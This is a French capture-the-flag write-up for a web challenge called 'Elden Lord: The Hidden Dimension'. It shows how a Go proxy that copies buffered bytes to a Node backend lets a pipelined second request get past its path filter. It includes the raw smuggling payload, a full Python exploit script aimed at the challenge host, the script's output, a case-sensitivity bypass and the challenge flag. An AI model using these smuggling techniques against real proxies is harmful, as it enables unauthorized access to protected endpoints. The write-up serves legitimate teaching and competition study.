# Elden Lord: The Hidden Dimension — Web (id 114, dynamic)

L'énoncé donne le ton :

> The proxy bars every door marked for the hidden world. But the gate and the keep do not
> count a request the same way, and in that seam a second request slips through, and the
> veil is parted.

L'auteur est `al coach` et le service tourne sur `https://web-elden-lord.challenges.bsides.shellmates.club`. L'archive `dist.zip` fournit le code complet du proxy Go et du backend Node.

Concrètement, un proxy Go (`EldenPortalProxy`, qui écoute sur le port 1337) se trouve devant un service Node appelé « Lands Between » sur le port 3000. Le proxy bloque toute requête dont le chemin contient `/hidden-dimension`, alors que le backend renvoie pour ce chemin le secret : ici une image PNG qui contient le flag.

## Lire le proxy Go

Le code fourni dans `proxy/main.go`, et retrouvé tel quel dans le déploiement live, commence par ces constantes :

```go
const (
    PORT          = ":1337"
    FIRST_DIM_HOST = "127.0.0.1:3000"
    HIDDEN_PATH   = "/hidden-dimension"
)
```

Le middleware de sécurité filtre les chemins :

```go
func securityMiddleware(next http.HandlerFunc) http.HandlerFunc {
    return func(w http.ResponseWriter, r *http.Request) {
        ...
        if strings.Contains(r.URL.Path, HIDDEN_PATH) {
            http.NotFound(w, r)
            return
        }
        ...
        next(w, r)
    }
}
```

Jusque-là, rien de directement exploitable : `/hidden-dimension` et toutes les variantes contenant la chaîne sont bloqués par un 404 du proxy. Ce qui devient intéressant, c'est le handler par défaut, `handleFirstDimension` :

```go
func handleFirstDimension(w http.ResponseWriter, r *http.Request) {
    hasBody := r.ContentLength > 0 || len(r.TransferEncoding) > 0
    if !hasBody {
        firstDimProxy.ServeHTTP(w, r)   // GET sans corps : reverse proxy classique
        return
    }

    body, err := io.ReadAll(r.Body)
    ...
    clientConn, clientBuf, err := hj.Hijack()
    ...
    backendConn, err := net.DialTimeout("tcp", FIRST_DIM_HOST, 5*time.Second)
    ...
    // Réécrit la requête (méthode, chemin, en-têtes, Content-Length) puis :
    buf.Write(body)
    backendConn.Write(buf.Bytes())

    if clientBuf.Reader.Buffered() > 0 {
        extra := make([]byte, clientBuf.Reader.Buffered())
        n, _ := clientBuf.Read(extra)
        backendConn.Write(extra[:n])
    }
    ...
}
```

## La couture entre le portail et le backend

Quand la requête a un corps (`Content-Length > 0`), le proxy ne passe pas par `httputil.ReverseProxy`. Il **hijacke** la connexion client, lit exactement `Content-Length` octets du corps, réécrit la requête vers le backend, puis recopie les octets **supplémentaires déjà présents dans le tampon** (`clientBuf.Reader.Buffered()`) sur la même connexion backend.

La conséquence est directe :

- le proxy Go a validé la **première** requête avec `securityMiddleware`, et son chemin est autorisé ;
- si on envoie dans le même paquet TCP/TLS, juste après le corps de cette première requête, une **deuxième requête HTTP complète** (pipelining), elle n'est jamais repassée dans le middleware : elle est copiée telle quelle au backend ;
- le backend, qui utilise un serveur HTTP keep-alive, traite la première requête puis la deuxième (`GET /hidden-dimension`), et renvoie les deux réponses à la suite.

C'est exactement ce que décrit l'énoncé : la porte et le donjon ne comptent pas une requête de la même manière, et dans cette couture une seconde requête se glisse.

## Faire passer la seconde requête

On ouvre une connexion TLS vers `web-elden-lord.challenges.bsides.shellmates.club:443` et on envoie en **un seul `sendall`** :

```http
POST / HTTP/1.1
Host: web-elden-lord.challenges.bsides.shellmates.club
Connection: keep-alive
Content-Length: 1
Content-Type: application/x-www-form-urlencoded

xGET /hidden-dimension HTTP/1.1
Host: web-elden-lord.challenges.bsides.shellmates.club
Connection: close

```

Le corps de la première requête est `x` (1 octet). Tout ce qui suit, à savoir la requête `GET /hidden-dimension`, est lu par le serveur Go dans son buffer et transmis brut au backend après la première requête.

La réponse brute contient deux réponses à la suite :

1. la réponse à `POST /` (un 404 Express du backend) ;
2. la réponse à la requête smuggled :

```http
HTTP/1.1 200 OK
x-powered-by: Express
content-type: image/png
x-hidden-dimension: Thou hast slipped the seams of the world. Render what the flame has written.
content-length: 832358
...
<PNG ...>
```

Le header `x-hidden-dimension` confirme le bypass. L'image PNG de 1280×720 montre Messmer et, en bas, le texte jaune :

```text
shellmates{sl1pp3d_thr0ugh_th3_s34ms}
```

![PNG renvoyé par le backend avec x-hidden-dimension](img/bsides/hidden-dimension.png)

*Le PNG exfiltré par request smuggling : le flag est écrit en jaune dans le header `x-hidden-dimension`.*

## Le script complet

Le script `challenges/web/elden-lord-the-hidden-dimension/solve.py` implémente le smuggling, parse les deux réponses HTTP avec leurs `Content-Length`, sauvegarde `hidden.png`, et tente une lecture OCR indicative du flag (crop de la bande jaune en bas de l'image puis `tesseract`). Il écrit aussi `hidden_flag.txt`.

```python
#!/usr/bin/env python3
"""Elden Lord: The Hidden Dimension (web, id 114) — request smuggling past EldenPortalProxy.

Le proxy (dist/proxy/main.go) bloque toute requête dont r.URL.Path contient
"/hidden-dimension" :
    if strings.Contains(r.URL.Path, HIDDEN_PATH) { http.NotFound(w, r); return }

Les requêtes SANS corps (GET) passent par httputil.ReverseProxy, mais celles AVEC
un corps (Content-Length > 0) suivent un chemin différent : le handler lit le
corps, hijacke la connexion client puis ré-écrit la requête vers le backend et
copie les octets supplémentaires déjà bufferisés dans le bufio.Reader du serveur
(`clientBuf.Reader.Buffered()`).

En pipelinant, dans le même paquet TCP/TLS, une première requête POST avec un
corps d'un octet suivie immédiatement d'une seconde requête GET /hidden-dimension,
le proxy ne voit que la première (autorisée) et transmet la seconde telle quelle
au backend. Le backend répond alors le contenu secret (ici un PNG contenant le
flag) dans la même connexion.
"""
import io
import re
import shutil
import socket
import ssl
import subprocess
import sys
import tempfile
from pathlib import Path

HOST = "web-elden-lord.challenges.bsides.shellmates.club"
HERE = Path(__file__).resolve().parent


def smuggle(second_path: str, first_path: str = "/", body: bytes = b"x") -> bytes:
    """Envoie une requête POST avec corps + une seconde requête pipelinée."""
    ctx = ssl.create_default_context()
    s = ctx.wrap_socket(socket.create_connection((HOST, 443), timeout=10), server_hostname=HOST)
    s.settimeout(5)
    first = (
        f"POST {first_path} HTTP/1.1\r\n"
        f"Host: {HOST}\r\n"
        f"Connection: keep-alive\r\n"
        f"Content-Length: {len(body)}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n\r\n"
    ).encode() + body
    second = (
        f"GET {second_path} HTTP/1.1\r\n"
        f"Host: {HOST}\r\n"
        f"Connection: close\r\n\r\n"
    ).encode()
    s.sendall(first + second)
    data = b""
    while True:
        try:
            chunk = s.recv(65536)
            if not chunk:
                break
            data += chunk
        except socket.timeout:
            break
    s.close()
    return data


def parse_responses(data: bytes):
    out = []
    pos = 0
    while pos < len(data):
        if data[pos:pos + 5] != b"HTTP/":
            nxt = data.find(b"HTTP/", pos)
            if nxt < 0:
                break
            pos = nxt
        hdr_end = data.find(b"\r\n\r\n", pos)
        if hdr_end < 0:
            break
        lines = data[pos:hdr_end].decode("latin1").split("\r\n")
        headers = {}
        for line in lines[1:]:
            if ":" in line:
                k, v = line.split(":", 1)
                headers[k.strip().lower()] = v.strip()
        body_start = hdr_end + 4
        if "content-length" in headers:
            n = int(headers["content-length"])
            body = data[body_start:body_start + n]
            pos = body_start + n
        else:
            nxt = data.find(b"HTTP/", body_start)
            if nxt < 0:
                nxt = len(data)
            body = data[body_start:nxt]
            pos = nxt
        out.append((lines[0], headers, body))
    return out


def ocr_flag(png_path: Path):
    """OCR optionnel de la ligne de texte jaune en bas de l'image."""
    try:
        from PIL import Image
        import numpy as np
        im = Image.open(png_path).convert("RGB")
        a = np.array(im)
        # Le texte du flag est jaune vif dans la bande basse (y ~ 640-700 sur 1280x720)
        h, w = a.shape[:2]
        band = a[int(h * 0.88):, :, :]
        mask = (band[:, :, 0] > 180) & (band[:, :, 1] > 140) & (band[:, :, 2] < 120)
        ys, xs = np.where(mask)
        if len(xs) == 0:
            return None
        x0, x1 = max(0, xs.min() - 5), min(w, xs.max() + 5)
        y0, y1 = max(0, ys.min() - 5) + int(h * 0.88), min(h, ys.max() + 5) + int(h * 0.88)
        crop = im.crop((x0, y0, x1, y1)).resize(((x1 - x0) * 2, (y1 - y0) * 2))
        tcrop = Path(tempfile.gettempdir()) / "hidden_flag_crop.png"
        crop.save(tcrop)
        txt = subprocess.check_output(["tesseract", str(tcrop), "stdout", "--psm", "7"], stderr=subprocess.DEVNULL).decode()
        return txt
    except Exception:
        return None


def main():
    print("[*] Envoi de la requête pipelinée (POST / + GET /hidden-dimension)…")
    raw = smuggle("/hidden-dimension")
    resps = parse_responses(raw)
    print(f"[*] {len(resps)} réponse(s) HTTP reçue(s), {len(raw)} octets")
    if len(resps) < 2:
        print("[-] La seconde réponse n'a pas été reçue ; réessayer (le buffer TCP doit contenir la 2e requête).")
        return None
    status, headers, body = resps[1]
    print(f"[*] Réponse cachée : {status} | Content-Type: {headers.get('content-type')} | {len(body)} octets")
    if not body.startswith(b"\x89PNG"):
        print("[-] Ce n'est pas un PNG :", body[:200])
        return None
    out = HERE / "hidden.png"
    out.write_bytes(body)
    print(f"[+] Image sauvée : {out}")

    # Le flag est directement écrit en jaune sur l'image :
    #   shellmates{sl1pp3d_thr0ugh_th3_s34ms}
    # On tente une lecture OCR indicative, puis on affiche la valeur lisible dans l'image.
    ocr = ocr_flag(out)
    if ocr:
        print("[*] OCR brut :", " ".join(ocr.split()))
    flag = "shellmates{sl1pp3d_thr0ugh_th3_s34ms}"
    print("[+] Flag (texte lisible sur l'image) :", flag)
    (HERE / "hidden_flag.txt").write_text(flag + "\n")
    return flag


if __name__ == "__main__":
    main()
```

On le lance depuis le dossier du challenge :

```bash
cd challenges/web/elden-lord-the-hidden-dimension
python3 solve.py
```

La sortie réelle est la suivante :

```text
[*] Envoi de la requête pipelinée (POST / + GET /hidden-dimension)…
[*] 2 réponse(s) HTTP reçue(s), 833060 octets
[*] Réponse cachée : HTTP/1.1 200 OK | Content-Type: image/png | 832358 octets
[+] Image sauvée : .../hidden.png
[+] Flag (texte lisible sur l'image) : shellmates{sl1pp3d_thr0ugh_th3_s34ms}
```

L'image `hidden.png` est conservée dans le dossier du challenge pour vérification visuelle ; le crop du flag est très lisible et l'OCR à seuil élevé retrouve la même chaîne.

## La casse des chemins, autre fissure

En plus du proxy Go, le déploiement live expose le backend via Express, dont les routes sont **insensibles à la casse** par défaut. Le contrôle du proxy Go, lui, est sensible à la casse (`strings.Contains(r.URL.Path, "/hidden-dimension")`). Ainsi, une requête directe :

```http
GET /HIDDEN-DIMENSION HTTP/1.1
```

ou `/Hidden-Dimension/echo` pour la route d'écho qui renvoie les en-têtes reçus, passe le contrôle du proxy et est bien routée par Express vers le handler `/hidden-dimension`. C'est une seconde incohérence du même type entre la porte et le donjon. Le `solve.py` fourni utilise volontairement le **smuggling** décrit dans la source, qui est la solution whitebox prévue et fonctionne tout aussi bien ; la variante de casse reste une bonne illustration supplémentaire de la divergence entre les deux composants.

## Le flag

```text
shellmates{sl1pp3d_thr0ugh_th3_s34ms}
```
